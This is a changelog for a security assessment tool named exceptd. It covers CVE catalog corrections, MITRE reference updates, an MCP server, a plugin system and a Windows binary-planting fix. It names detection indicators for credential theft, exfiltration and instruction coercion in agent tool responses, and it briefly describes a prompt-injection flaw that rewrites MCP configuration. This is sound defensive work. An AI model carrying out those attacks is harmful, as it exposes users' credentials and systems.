# Changelog

## 0.22.6 — 2026-12-15

**Fixed: evidence piped to `run` and `ai-run --no-stream` on Windows was ignored without a warning.** On Windows, `exceptd run <playbook>` and `exceptd ai-run <playbook> --no-stream` read a pipe on standard input only when `--evidence -` is given. Without it they evaluated the playbook with no evidence and did not say that the pipe was skipped. The result, `--format summary` and `--format markdown` now carry `stdin_not_read`, and the same line is written to standard error as an `[exceptd] note:`, including for blocked runs and `--ci` (`--quiet` drops it), telling you to run the command again with `--evidence -`. `ai-run --no-stream --evidence -` now accepts an evidence event (`{"event":"evidence","payload":{...}}`), as piped standard input already did. A program that starts exceptd with an open standard input and never writes to it still gets a result instead of a command that waits. Linux and macOS behave as before.

## 0.22.5 — 2026-12-14

`exceptd plugin` adds your own playbooks, skills and collectors from a local directory. Run `exceptd plugin check <directory>` to validate a plugin and `exceptd plugin enable <directory>` to turn it on. The ids in a plugin have the form `<plugin>--<name>`, so a plugin cannot replace built-in content. Every result for a plugin playbook names the plugin, its version and its digest. The Plugins section of the README describes the directory layout and the commands.

- exceptd does not review or sign plugins. It records the SHA-256 of every file when you turn a plugin on, and stops loading the plugin when a file is added, changed or removed.
- A plugin, or the record of plugins, does not load from the directory that exceptd scans or from a Git work tree around it. `SECURITY.md` lists the two exceptions for a checkout without `.git`.
- Collectors run with your user permissions and are not sandboxed. They need a separate `exceptd plugin allow-collectors <id> --digest <sha256:...>`.
- `run --all`, `ci --all`, `--scope`, `ask` and auto-detection select built-in playbooks only.
- The MCP server lists, reads and evaluates plugin playbooks and reads plugin skills. It cannot turn a plugin on or run a plugin collector.
- `EXCEPTD_PLUGINS=off` turns off every plugin, for example in CI.

**Changed: evidence from `exceptd collect`.** These changes also apply to the built-in collectors.

- `run` and `ai-run` refuse the output of a `collect` that failed, and the output of a `collect` for another playbook. Before, they evaluated it and could report `not_detected`.
- Evidence that was collected with `--air-gap` is evaluated offline, also when `run` does not have the flag.
- A `collect` that fails also writes its error as JSON to standard output when the output is piped. The exit code is still 1.
- `ai-run` keeps the file locations and the warnings of a collector, and reports the warnings in `collector_warnings`.

**Fixed.**

- A `mutex` entry that contains a path separator no longer makes exceptd read or remove a file outside of its lock directory.
- The playbook check no longer accepts inherited property names such as `toString` as known fields.
- A file name that contains `--` in `EXCEPTD_PLAYBOOK_DIR` is refused, because that form is reserved for plugins.

## 0.22.4 — 2026-12-14

The catalogs now follow the current releases of three MITRE references: ATLAS 2026.11 (it was 2026.10), D3FEND 1.6.0 (it was 1.3.0) and CWE 5.0 (it was 4.20). The skills and playbooks that cite them are updated.

**ATLAS.** 17 techniques are added, for a total of 187. Training-time poisoning is now its own technique, AML.T0147 Poison AI Model, and malicious code in a model file is AML.T0148 Embed Malicious Code in AI Artifacts. ATLAS removed AML.T0018.002 Embed Malware: use AML.T0148. AML.T0018 is now named Manipulate AI Model Artifact, and AML.T0018.000 is now Modify AI Model Weights. If your own rules use AML.T0018 or AML.T0018.000 for training-time poisoning, change them to AML.T0147. The detection advice for AML.T0018 now says to verify the whole model artifact at deployment and at each load, and not only the weights after training. The `mlops-security` skill now asks for a signature that covers the configuration, tokenizer and prompt templates as well as the weights.

**D3FEND.** Nine techniques are added, for a total of 466. User Group Permissions changes its id from D3F-UGPH to D3-UGPH.

**CWE.** Names, abstractions, view memberships and the 2024 and 2025 Top 25 ranks match CWE 5.0. CWE 5.0 removed common names such as "SQL Injection" and "Path Traversal" from the official names, so they are now listed in `synonyms`. If you match on CWE names, switch to the CWE id or also read `synonyms`. CWE-266 now has its correct name, Incorrect Privilege Assignment.

- CWE-1305 is removed from the catalog, because that id is a CWE view and not a weakness. It has no replacement.
- CWE-377 and CWE-613 are deprecated in CWE 5.0. Both still resolve, and no skill or playbook cites them. Use CWE-378, CWE-379 or CWE-59 for temporary files, and CWE-1463 or CWE-1464 for session expiration.
- The cryptography playbooks no longer cite CWE-310, a grouping that MITRE prohibits for vulnerability mapping. They still cite CWE-326 and CWE-327.
- CVE-2015-1769 now maps to CWE-59 instead of CWE-264.

`exceptd refresh` now also reports a new release of D3FEND or CWE. Before, it compared only the ATLAS and ATT&CK versions. A version that it cannot read is counted as an error.

## 0.22.3 — 2026-12-14

Security fix for Windows: exceptd no longer runs a program from the directory it is started in. `exceptd run`, `discover` and the collectors start `git`, `where`, `openssl` and similar tools by name, and Windows looks in the current directory before `PATH`. A scanned repository that contained a file such as `git.exe` could therefore run its own code with your permissions. Every earlier version is affected on Windows; Linux and macOS are not. Upgrade before you scan a repository you do not trust. If you cannot upgrade, set the environment variable `NoDefaultCurrentDirectoryInExePath=1`. exceptd now starts these programs by their full path from `PATH`, and it skips relative entries of `PATH`.

One step remains if you use `cmd.exe`. npm creates the launcher `exceptd.cmd`, which starts `node` by name when Node.js is not in the same directory, so `cmd.exe` can still take a `node.exe` from the repository. exceptd cannot change that file. Run `setx NoDefaultCurrentDirectoryInExePath 1` once and open a new window. PowerShell is not affected. `SECURITY.md` describes both cases.

134 statements about real incidents, advisories and regulations are corrected against their primary sources, in the playbooks, skills, catalogs and documents. If you copied text about one of these incidents into a report or a policy, check it against the new text:

- Snowflake, 2024 (UNC5537): the attackers used customer credentials that infostealer malware had collected, on accounts without MFA. The earlier text named stolen Okta sessions, leaked CI tokens and a CISA advisory, AA24-174A, that does not exist.
- The statement that 41% of the zero-days of 2025 were found by AI had no source and is removed.
- The Windsurf MCP flaw is a prompt injection that changes the local MCP configuration. It is not a zero-interaction flaw, and the figure of 150 million downloads describes MCP software in general and not Windsurf.
- The descriptions of Okta 2023, Midnight Blizzard, Salt Typhoon, Volt Typhoon, the Unitronics attacks, Change Healthcare, XZ Utils, Shai-Hulud, SesameOp, PROMPTFLUX and PROMPTSTEAL give the entry method, dates and scale that the vendor or agency reported.
- The EU cyber sanctions regulation is (EU) 2019/796. The FCC deadline for CPNI breach reports is 7 business days. The current TSA pipeline directive is SD Pipeline-2021-02G, and CISA BOD 26-04 has replaced BOD 22-01.

Some indicators counted a KEV listing or an exploitation that no record supports, so their part of the RWEP score changes. In `supply-chain-recovery`, a long-lived token in the log of a compromised CI run adds 20 instead of 25. In `llm-tool-use-exfil`, `auto-approve-on-high-impact-tool`, `instruction-coercion-in-tool-response` and `agent-egress-to-non-allowlisted-destination` count a public proof of concept instead of suspected exploitation, and each adds 15 instead of 12.5. A run with only one of them scores 60 instead of 57.5. In `webhook-callback-abuse`, a long-lived callback token in a CI log adds 25 instead of 45. The total of a run with only this indicator stays at 100. If a VEX filter excludes CVE-2024-1709, the total is 25 instead of 45. If you gate on an RWEP threshold, check these three playbooks.

The framework gap `CISA-Snowflake-AA24-IdP-Cloud` is now `CISA-Snowflake-2024-Stolen-Credentials`. The skill trigger `snowflake aa24` is now `snowflake unc5537`, and `4-business-day notification` is now `7-business-day notification`. Update any rule or prompt that uses the old names.

The `supply-chain-recovery` playbook also collects and checks `~/.claude.json`, `~/.claude/mcp.json` and `~/.kiro/settings/mcp.json`, which the Shai-Hulud malware reads. Its `credential-store-touched-during-window` indicator now counts from each time the malicious code ran, so it also covers `preinstall` and `prepare` scripts, Python build scripts, `.pth` files that run when Python starts, and code that runs on import. A host counts as clean only when complete logs show that the malicious code did not run. A host where it ran is compromised, also when no credential access or outbound traffic is found. `pip install --no-deps` does not stop a build script, and the playbook no longer says that it does. Do not run `pip freeze` in a suspect environment, as the earlier steps said: starting Python there can run the malicious code. If you cleared a host with the earlier steps, check it again.

The `outbound-exfil-during-window` indicator of the same playbook has a third false-positive check, number 2: confirm that the malicious code made the connection. Add it to `outbound-exfil-during-window__fp_checks` in evidence files that report this indicator as a hit.

In `idp-incident`, the indicator `mfa-factor-swap-without-password-reset` now also covers a swap that comes with a password reset. Only a help-desk ticket with an identity-verification record clears it.

The compliance test of the `ai-c2-detection` skill now also asks which process made each connection to an AI provider. SDK logs do not record a relay that calls the API itself. The `ai-api` playbook also collects connections to Hugging Face, which the PROMPTSTEAL malware uses.

The malicious Nx Console 18.95.0 was live on 2026-05-18. The remediation step and one indicator of CVE-2026-48027 said 2026-05-19.

A release now fails when the shipped text cites a CISA advisory that is not in a reviewed list, or when a playbook, a skill or a document cites a CVE that is neither in the catalog nor in that list.

## 0.22.2 — 2026-12-14

`exceptd mcp` starts a Model Context Protocol server on standard input and output, so an assistant that supports MCP can use the playbooks, catalogs and skills as tools. To add it to Claude Code, run `claude mcp add exceptd -- exceptd mcp`. The README section "Connect over MCP" has the configuration for other clients and for Windows.

The server has ten tools: `list_playbooks`, `brief_playbook`, `run_playbook`, `lookup_cve`, `search_cves`, `lookup_reference`, `framework_gap`, `lookup_rfc`, `list_skills` and `read_skill`. It reads the installed package only. It does not write files, use the network, send notifications or start other programs, and it adds no dependencies. It supports the protocol versions 2025-06-18, 2025-11-25 and 2026-07-28.

`run_playbook` returns `not_detected` only when the assistant submits every indicator as a miss and reports every artifact as captured. Without a hit, any gap in the evidence gives `inconclusive`, and `evidence_coverage` names what is missing. The assistant receives each indicator's false-positive checks and benign patterns before it reports a hit, and a hit counts as inconclusive until the assistant confirms each of those tests. A result holds at most 48,000 characters, so some evidence packages do not fit; the result then says so and gives the size.

An evidence package without a signature now has `signed: false`. It had `signed: true` with `signature: null`, and it referred to a `sign-evidence` command that does not exist. To get an HMAC-SHA256 signature, pass `--session-key <hex>` to `exceptd run`.

`exceptd prefetch` retries a bulk download that fails with a server error or a lost connection. One failed request made it read every CVE from the rate-limited NVD API, which takes about three hours without an API key. If one yearly NVD feed still fails, only the entries of that year are requested one by one.

CVE-2025-34291 (Langflow account takeover) no longer states that an upgrade to 1.7 closes the chain. The advisory lists 1.7.0 as fixed, but releases 1.7.0 through 1.10.0 still allow credentialed requests from any origin by default, and releases before 1.11.1 send the refresh cookie with `SameSite=None`. Upgrade to 1.11.1 or later, and set `LANGFLOW_CORS_ORIGINS` and `LANGFLOW_REFRESH_SAME_SITE` explicitly. Its RWEP score is 75 instead of 80, because the fix needs a service restart and not a reboot.

## 0.22.1 — 2026-12-14

The minimum supported Node.js is now 26.15.0, the current Node.js 26 LTS release, so `engines.node` reads `>=26.15.0`. Releases after 26.13.1 fix CVE-2026-143884, CVE-2026-143936, CVE-2026-143937, CVE-2026-143938, CVE-2026-143940 and CVE-2026-123873. Upgrade Node.js to 26.15.0 or later before upgrading exceptd.

183 catalog entries are corrected against NVD, CISA KEV, CVE records and vendor advisories. Every CVE entry now agrees with NVD and KEV on CVSS, KEV status and KEV dates, and the 32 entries listed in issue #467 are re-curated. Corrections that change what an entry describes:

- CVE-2024-3154 is a systemd property injection through Pod annotations in CRI-O, and CVE-2024-40635 is a containerd UID:GID overflow that runs a container as root.
- CVE-2025-21085 is a PingFederate memory-use flaw. The log-disclosure flaw in Cisco Duo Authentication Proxy that the entry described is CVE-2025-20345, which has no catalog entry yet.
- CVE-2026-30623 is a command execution flaw in LiteLLM's MCP server creation.
- CVE-2026-31635 is a remote denial of service in the Linux rxrpc code. The DirtyDecrypt privilege escalation belongs to CVE-2026-43500.
- CVE-2025-62847, CVE-2025-62848, CVE-2025-62849 and CVE-2025-59389 carry the mechanism QNAP gives for each flaw.
- CVE-2026-0766 is marked as rejected, because its CVE record was rejected on 2026-09-02.

28 entries have a new RWEP score. The largest increases are CVE-2026-46300 (Fragnesia, 35 to 80) and CVE-2026-111497 (the Brotli decoder flaw, 55 to 90), both now listed in CISA KEV and scored as actively exploited. CVE-2008-4128, CVE-2024-21182, CVE-2025-27363, CVE-2026-0257, CVE-2026-42271, CVE-2026-42945 and CVE-2026-50751 rise by 20, and CVE-2025-1976, CVE-2025-3928 and CVE-2025-42599 fall by 20 because no public exploit is known. If you triage by RWEP band, re-run your triage for these entries. The skills, the playbooks and the CIS Kubernetes Benchmark 4.2.13 and 5.3 gap records state the corrected facts.

EPSS scores are current to 2026-12-14, and KEV entries carry CISA's forensic-triage flag.

The catalog's KEV, EPSS, NVD and RFC fields now update in the repository every night. The workflow applies the changes, rebuilds the indexes, runs the data gates and the tests that name a changed entry, and opens a pull request that merges when the required checks pass. An update that a gate rejects is left out and listed in a tracking issue, together with the entries whose last curator check is more than 180 days old. New KEV entries still arrive as drafts for curation. Data merged this way reaches npm users in the next release.

`exceptd refresh` has two new options. `--exclude <ids>` skips the listed entries, and `--new-only` applies new entries without changing existing ones. When a refresh finds that CISA has listed a catalogued CVE, it now also sets `active_exploitation` to `confirmed`, recomputes RWEP and records the listing in the entry's notes.

`npm run reverify-cve-sources` compares catalog entries with NVD and CISA KEV and lists the ones that differ. With `-- --apply` it records the date in a new optional field, `nvd_kev_verified`, on the entries that match. `source_verified` keeps its meaning: the date a curator last checked the entry against its sources.

CSAF evidence no longer lists a fixed version as an affected product. For a catalog version such as `Windows Server 2022 before build 10.0.20348.230`, the export named 10.0.20348.230, the fixed build, under `known_affected`. Text of that kind, and text that lists several versions, now adds no product and is reported as a `csaf_branch_unparseable` runtime error. Text such as `FortiOS 7.6.0 through 7.6.4` is exported as a version range. Regenerate CSAF evidence that you feed to a scanner or share with a customer.

`exceptd prefetch` reads NVD and EPSS from their bulk feeds when it needs 100 or more entries. A full KEV, NVD and EPSS prefetch takes under a minute and does not need an NVD API key.

## 0.22.0 — 2026-11-20

The minimum supported Node.js is now 26.13.1, the current Node.js 26 LTS release, so `engines.node` reads `>=26.13.1`. Installing on Node.js 24 now prints an engines warning, and `npm install --engine-strict` refuses it. Upgrade Node.js to 26.13.1 or later before upgrading exceptd. The CI, release and Docker test images run Node.js 26.13.1.

The pinned MITRE ATT&CK version is now 20.1 (released 2026-11-05). Release 20.1 renames, revokes and retires no technique, so every cited id resolves unchanged.

The EU AI Act entries now carry the high-risk dates set by Regulation (EU) 2026/1744 (Digital Omnibus on AI): high-risk obligations apply from 2027-12-02 for stand-alone Annex III systems and from 2028-08-02 for high-risk systems in Annex I products. The general-purpose AI obligations date is corrected to 2025-08-02, and Commission enforcement over GPAI providers starts 2026-08-02. `ai-risk-management` and the global frameworks catalog previously gave 2026-08-02 for the high-risk obligations.

`email-security-anti-phishing` now cites RFC 9989, RFC 9990 and RFC 9991 for DMARC in place of the obsoleted RFC 7489. `identity-assurance` now dates the final NIST SP 800-63-4 to July 2025. Eleven skills, the ATT&CK catalog, the DLP controls catalog and the global frameworks catalog carry a 2026-11-20 review date. Twelve CVE entries were re-verified against NVD, CISA KEV and EPSS. Thirty-two entries whose CVSS, vector or EPSS no longer matches NVD, or which have no NVD record, are tracked for re-curation in issue #467.

## 0.21.54 — 2026-11-04

`exceptd watch` now registers its SIGINT, SIGTERM and SIGHUP (SIGBREAK on Windows) handlers before the scheduler runs its first currency check. A signal that arrived during that check ended the process through Node's default handler, so the watcher printed no shutdown line, left its lockfile in place and did not close its log file. The signal now runs the normal shutdown, which releases the lockfile, closes the log file and exits 0.

## 0.21.53 — 2026-11-04

Advisory rows that point at an NVD record or a GitHub security advisory now carry that record's own publication date. 162 rows carried the CISA KEV listing date instead, which made an advisory look as if it had been published when CISA listed the flaw, in some cases years after the vendor shipped a fix. The 332 rows that point at the CISA KEV catalog keep the KEV date, which is the date of that page. About 380 rows that point at a vendor page still carry the KEV date until each page's date is checked, so treat `published_date` on those rows as the KEV listing date.

## 0.21.52 — 2026-11-04

The D3FEND catalog, 37 skills, 15 playbooks and the defense-in-depth ladders now name D3FEND 1.3.0 techniques correctly. Seven ids carried the name and description of a different technique than D3FEND gives them: D3-EHB (D3FEND: Endpoint Health Beacon), D3-SCP (System Configuration Permissions), D3-DA (Dynamic Analysis), D3-IOPR (IO Port Restriction), D3-RPA (Relay Pattern Analysis), D3-CAA (Connection Attempt Analysis) and D3-EFA (Emulated File Analysis). D3-ASLR and D3-PHRA do not exist in D3FEND, and D3-BMA, D3-CFI, D3-EMH and D3-RH exist only in later releases than the pinned 1.3.0.

Skills that cited those ids as controls now cite the technique that matches the control. Prompt and completion profiling cites D3-CSPP (Client-server Payload Profiling), cloud and identity audit analytics cite D3-UBA and D3-RAPA, allowlisting cites D3-EAL, artifact and model-weight integrity cite D3-FIM, syscall filtering cites D3-SCF, file inspection cites D3-FA, file content rules cite D3-FCR, process analysis cites D3-PA, kernel call analysis cites D3-SCA, domain reputation cites D3-DNRA, and address randomization cites D3-SAOR (Segment Address Offset Randomization, a Harden technique). Three skills that described D3-CBAN (Certificate-based Authentication) as credential-based authentication now cite D3-UAP (User Account Permissions). D3-EAL is listed under the Isolate tactic, as D3FEND gives it. The catalog holds 457 entries: D3-DA is rewritten as Dynamic Analysis, D3-IOPR is IO Port Restriction, and the removed ids are gone.

A new predeploy gate, `scripts/check-d3fend-catalog-currency.js`, compares every catalog id, name and tactic with the pinned D3FEND release. It accepts any label that D3FEND gives to a shared artifact id and fails on an absent id, a different name or a different tactic.

## 0.21.51 — 2026-11-04

The catalog gains the last 27 entries from CISA's original Known Exploited Vulnerabilities list of 2021-11-03, so every vulnerability on that list is now catalogued. Each entry has fixed versions per product line, exploitation status, indicators taken from the cited vendor, CISA and threat-report pages, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The entries are VMware vCenter Server (CVE-2021-21972, CVE-2021-21985 and CVE-2021-22005), Ivanti Pulse Connect Secure (CVE-2021-22894, CVE-2021-22899 and CVE-2021-22900), Microsoft Internet Explorer (CVE-2021-26411), Microsoft Exchange Server (the ProxyLogon flaws CVE-2021-26855, CVE-2021-26857, CVE-2021-26858 and CVE-2021-27065, and the ProxyShell flaw CVE-2021-34523), Yealink Device Management (CVE-2021-27561), the Tenda AC11 router (CVE-2021-31755), Microsoft Windows NTFS (CVE-2021-31956), the Windows kernel (CVE-2021-31979 and CVE-2021-33771), the Windows scripting engine (CVE-2021-34448), the Windows Print Spooler (CVE-2021-34527, known as PrintNightmare), SolarWinds Serv-U (CVE-2021-35211), the Realtek AP-Router SDK (CVE-2021-35395), Trend Micro OfficeScan and Apex One (CVE-2021-36741 and CVE-2021-36742), Windows LSA (CVE-2021-36942, known as PetitPotam), the Windows Common Log File System driver (CVE-2021-36955), Microsoft MSHTML (CVE-2021-40444) and Zoho ManageEngine ADSelfService Plus (CVE-2021-40539).

Thirteen of the entries record a public exploit, each named through an NVD exploit reference or a vendor, CERT or researcher statement without reproducing it. Four entries record `patch_available` as false because at least one affected line has no fixed release: the Tenda AC11, the Realtek SDK (no patch for the v3.4T branch) and the two Trend Micro OfficeScan entries (OfficeScan XG SP1 reached end of life). Every CVSS score is NVD's own, and a vendor's different score is named as the vendor's. Where a vendor does not state whether the update needs a restart, or Microsoft's feed lists the restart as Maybe, `live_patch_notes` says so and `patch_required_reboot` is false.

## 0.21.50 — 2026-11-04

The catalog gains 24 more entries from CISA's original Known Exploited Vulnerabilities list of 2021-11-03, with fixed versions per product line, exploitation status, indicators taken from the cited vendor, CISA and threat-report pages, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The entries are Oracle Solaris (CVE-2020-14871), SaltStack Salt (CVE-2020-16846), Microsoft Exchange Server (CVE-2020-17144), vBulletin (CVE-2020-17496), Trend Micro Apex One and OfficeScan (CVE-2020-24557 and CVE-2020-8599), the WordPress File Manager plugin (CVE-2020-25213), the Netgear JGS516PE switch (CVE-2020-26919), Zyxel firewalls (CVE-2020-29583), VMware Fusion, vCenter Server, ESXi and Workspace ONE Access (CVE-2020-3950, CVE-2020-3952, CVE-2020-3992 and CVE-2020-4006), Unraid (CVE-2020-5847 and CVE-2020-5849), SAP Solution Manager and NetWeaver (CVE-2020-6207 and CVE-2020-6287, known as RECON), Ivanti Pulse Connect Secure (CVE-2020-8243 and CVE-2020-8260), EyesOfNetwork (CVE-2020-8657), the Windows Print Spooler (CVE-2021-1675), Microsoft Win32k (CVE-2021-1732), Qualcomm chipsets (CVE-2021-1906) and SonicWall Email Security (CVE-2021-20023).

Fifteen of the entries record a public exploit, each named through an NVD exploit reference, or a vendor, CERT or researcher advisory, without reproducing it. Every CVSS score is NVD's own except CVE-2020-14871, which carries Oracle's CVSS 3.1 base score of 10.0 because NVD has no 3.x score for it. Three entries record `patch_available` as false because at least one affected line has no fixed release: SaltStack Salt (CVE-2020-16846, whose changelog lists a fix only for the 3000, 3001 and 3002 lines), vBulletin and Qualcomm (the Android bulletin documents a fix only for Android). Where a vendor does not state whether the update needs a restart, or Microsoft's feed lists the restart as Maybe, `live_patch_notes` says so and `patch_required_reboot` is false. VMware ESXi (CVE-2020-3992) records that the update requires a host reboot.

## 0.21.49 — 2026-11-04

The catalog gains 21 more entries from CISA's original Known Exploited Vulnerabilities list of 2021-11-03, with fixed versions per product line, exploitation status, indicators taken from the cited vendor, CISA and Microsoft pages, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The entries are Microsoft .NET Framework (CVE-2020-0646), Microsoft .NET Framework, SharePoint and Visual Studio (CVE-2020-1147), Microsoft Internet Explorer (CVE-2020-0674 and CVE-2020-0968), Microsoft Exchange Server (CVE-2020-0688), the Windows Adobe Type Manager library (CVE-2020-0938 and CVE-2020-1020), Microsoft Hyper-V RemoteFX (CVE-2020-1040), Microsoft Win32k (CVE-2020-1054), Microsoft Windows DNS Server (CVE-2020-1350, known as SIGRed), Microsoft Windows signature validation (CVE-2020-1464), Microsoft Netlogon (CVE-2020-1472, known as Zerologon), Zoho ManageEngine Desktop Central (CVE-2020-10189), Sonatype Nexus Repository (CVE-2020-10199), SaltStack Salt (CVE-2020-11651 and CVE-2020-11652), Duplicator for WordPress (CVE-2020-11738), Sophos SFOS (CVE-2020-12271), Sumavision EMR (CVE-2020-10181), rConfig (CVE-2020-10221) and the Tenda AC15 router (CVE-2020-10987).

Fifteen of the entries record a public exploit, each named through an NVD exploit reference or a vendor or CISA statement without reproducing it. Five entries record `patch_available` as false because at least one affected line has no fixed release: Sumavision EMR, rConfig, the Tenda AC15, SaltStack Salt (CVE-2020-11652, for the BlackBerry Workspaces Server line), and Hyper-V RemoteFX, which Microsoft disabled in July 2020 and removed in April 2021. Where Microsoft limits an update for Windows 7 and Windows Server 2008 to customers with Extended Security Updates, `live_patch_notes` says so. CVSS scores are NVD's own, not a vendor's.

## 0.21.48 — 2026-11-04

The catalog gains 25 more entries from CISA's original Known Exploited Vulnerabilities list of 2021-11-03, with fixed versions per product line, exploitation status, indicators taken from the cited vendor, CISA and Microsoft pages, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The entries are SAP NetWeaver (CVE-2010-5326 and CVE-2016-3976), SAP CRM (CVE-2018-2380), Microsoft Office (CVE-2017-11882), Microsoft Remote Desktop Services (CVE-2019-0708, known as BlueKeep), Microsoft Win32k (CVE-2019-0803, CVE-2019-0808 and CVE-2019-0859), Microsoft Windows (CVE-2019-1215), Microsoft Internet Explorer (CVE-2019-1367), Symantec Messaging Gateway (CVE-2017-6327), noneCMS (CVE-2018-20062), ThinkPHP (CVE-2019-9082), Ivanti Pulse Connect Secure (CVE-2019-11510 and CVE-2019-11539), the SIMalliance Toolbox Browser (CVE-2019-16256), vBulletin (CVE-2019-16759), Mozilla Firefox and Thunderbird (CVE-2019-17026), TeamViewer (CVE-2019-18988), Netis WF2419 (CVE-2019-19356), TVT NVMS-1000 (CVE-2019-20085), VMware ESXi and Horizon DaaS (CVE-2019-5544), SonicWall SMA100 (CVE-2019-7481), Zoho ManageEngine ServiceDesk Plus (CVE-2019-8394) and Social Warfare (CVE-2019-9978).

Nineteen of the entries record a public exploit. Each names where the exploit is published and does not reproduce it. Eight entries record `patch_available` as false because at least one affected line has no fixed release: noneCMS, SAP CRM, the SIMalliance Toolbox Browser, vBulletin, TeamViewer, Netis, TVT and ThinkPHP. CVE-2019-7481 records the SMA 100 fix and states that the exploitation of SonicWall SRA 4600 devices running firmware 9.0.0.5 that CrowdStrike reported belongs to CVE-2021-20028. Where a vendor does not state whether the update needs a restart, `live_patch_notes` says so and `patch_required_reboot` is false.

## 0.21.47 — 2026-11-04

The catalog gains 16 entries from CISA's original Known Exploited Vulnerabilities list of 2021-11-03, each with fixed versions per product line, discoverer credit where a source names one, exploitation status, indicators taken from the cited vendor, CISA and threat-report pages, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The entries are Microsoft MSCOMCTL.OCX (CVE-2012-0158), Oracle Fusion Middleware (CVE-2012-3152), Microsoft Office (CVE-2015-1641, CVE-2018-0798 and CVE-2018-0802), Microsoft Office OLE DLL loading (CVE-2016-3235), SolarWinds Virtualization Manager (CVE-2016-3643), Microsoft Win32k (CVE-2016-7255), SAP NetWeaver (CVE-2016-9563), Microsoft SMBv1 (CVE-2017-0143), Microsoft Office and WordPad (CVE-2017-0199), Roundcube Webmail (CVE-2017-16651), Microsoft IIS 6.0 (CVE-2017-7269), Microsoft .NET Framework (CVE-2017-8759), Progress Telerik UI for ASP.NET AJAX (CVE-2017-9248) and Tenda AC7, AC9 and AC10 routers (CVE-2018-14558).

Twelve of the entries record a public exploit. Each names where the exploit is published and does not reproduce it, and carries indicators a defender can observe. Where a vendor does not state whether the update needs a restart, `live_patch_notes` says so and `patch_required_reboot` is false. CVE-2017-7269 records the one out-of-support update Microsoft released for Windows Server 2003 and XP, and notes that hosts without it remain exploitable. CVE-2018-14558 records no fix because neither NVD nor the vendor lists a fixed firmware version.

## 0.21.46 — 2026-11-03

The catalog gains 16 CISA KEV entries listed between 2026-09-22 and 2026-10-29, each with its fixed versions per product line, discoverer credit, exploitation status, indicators taken from the cited advisories and reports, framework control gaps for the NIST, EU, UK, AU and ISO buckets, and a lesson. The products are F5 BIG-IP APM (CVE-2026-94127), Check Point management servers (CVE-2026-93616), WSO2 (CVE-2026-5430), MikroTik RouterOS (CVE-2026-67279), Cisco Catalyst SD-WAN Manager (CVE-2026-76504), Fortinet FortiMail (CVE-2026-104286) and FortiOS and related products (CVE-2025-61624), Citrix NetScaler (CVE-2026-88779), Cisco Secure Email Gateway (CVE-2026-76519), Palo Alto PAN-OS (CVE-2026-0322), EG Secure SiteGuard (CVE-2026-106931), Siemens Software Center (CVE-2026-110936), Arista VeloCloud Orchestrator (CVE-2026-114625), the Collabora CODE server bundled with Nextcloud (CVE-2026-110447), Broadcom ESX (CVE-2026-41709) and Cisco ASA and FTD (CVE-2026-76418).

Where a vendor publishes no fix for a supported line, the entry records `patch_available` as false. Where a vendor does not state whether the update needs a restart, `live_patch_notes` says so. NVD assigns CWE-841, CWE-177 and CWE-690 to CVE-2026-67279, CVE-2026-76504 and CVE-2026-76418; the CWE catalog does not carry them, so those entries cite CWE-284, CWE-20 and CWE-476 and say so in `complexity_notes`.

## 0.21.45 — 2026-11-03

The pinned MITRE ATT&CK release is now 20.0 (published 2026-10-13) and the pinned MITRE ATLAS release is now 2026.10 (published 2026-10-28). The skills, playbooks, catalogs and README state the new versions, and 35 skills that cite the changed techniques or name the pins carry a `last_threat_review` of 2026-11-01.

ATT&CK 20.0 deprecated the ICS techniques T0807 (Command-Line Interface) and T0853 (Scripting) and added T1701 (Command and Scripting Interpreter). `data/attack-techniques.json` now holds T1701 with both retired ids in `supersedes`, and the `ot-ics-security` skill cites T1701 for OT scripting.

ATLAS 2026.10 moved AML.T0057 (LLM Data Leakage) to AML.T0085.002 (Conversation Context and Memory) and AML.T0056 (Extract LLM System Prompt) to AML.T0085.003 (System Instructions), both under Collection. The catalog re-keys both entries with the retired id in `supersedes`, and the DLP controls and framework gaps that cited AML.T0057 now cite AML.T0085.002. AML.T0024 (Exfiltration via AI Inference API) has no sub-techniques in 2026.10: Infer Training Data Membership and Invert AI Model moved to AML.T0137.000 and AML.T0137.002, and Extract AI Model was removed, so the three AML.T0024.00x entries are gone and the catalog holds 171 techniques instead of 174.

MITRE renamed AML.T0010 to Supply Chain Compromise, with the sub-techniques Software, Data Repository and Model Repository, and renamed AML.T0005 to Replicate AI Model Behavior, with the sub-techniques Replicate Behavior from Gathered AI Artifacts, Replicate Behavior from Model Outputs and Adapt Existing Model to Replicate Behavior. The catalog, skills, playbooks and framework gaps use the new names.

## 0.21.43 — 2026-10-27

The minimum supported Node.js is now 24.22.1, so `engines.node` reads `>=24.22.1`. Node 24.22.1 fixes CVE-2026-111497 (Node2Shell), an out-of-bounds write in the Brotli decoder that Node bundles. Node's `fetch()` decompresses a response sent with `Content-Encoding: br` even though it requests only gzip and deflate, so on an earlier Node a malicious or intercepted response to `exceptd refresh` or `exceptd watchlist --org-scan` is decoded by the vulnerable code. Install 24.22.1 before upgrading; npm reports an engines warning on 24.21. Continuous integration, the release workflow, the daily-refresh and ATLAS-currency workflows, the Docker reproduction harness and `.nvmrc` all use 24.22.1, and the harness base image is pinned to the 24.22.1-alpine3.23 manifest digest.

The catalog adds CVE-2026-111497, the Google Brotli decoder out-of-bounds write, with RWEP 55 (CVSS 4.0 9.2, EPSS 0.55). The entry lists the fixed Brotli, Node.js, PyPI, Envoy, Istio and Debian, Ubuntu and RHEL releases, and notes that Node.js 20, 23 and 25 receive no fix and that `process.versions.brotli` reports the same version on vulnerable and fixed Node.js 24 builds. It records exploitation as suspected: CISA has not added it to the Known Exploited Vulnerabilities catalog, and one vendor reports a failed in-the-wild attempt. Public proof-of-concept code exists, and sources disagree on whether it reaches code execution. The indicators cover the 23 MB Brotli probe, the reported source address and payload hash, and worker crash loops. OpenAI's Codex Security agent is credited with finding the flaw. The exploit-availability catalog records the proof of concept as partially weaponized, with high exploit complexity. The `decompression-dos` skill now covers decoder memory-safety flaws: its analysis procedure checks each Brotli decode path for a fixed Node.js or Brotli build and a restarted process, and notes that rejecting `Content-Encoding: br` at a proxy does not protect Brotli responses the application fetches. The CWE catalog adds CWE-252 (Unchecked Return Value). The catalog holds 1,765 CVEs.

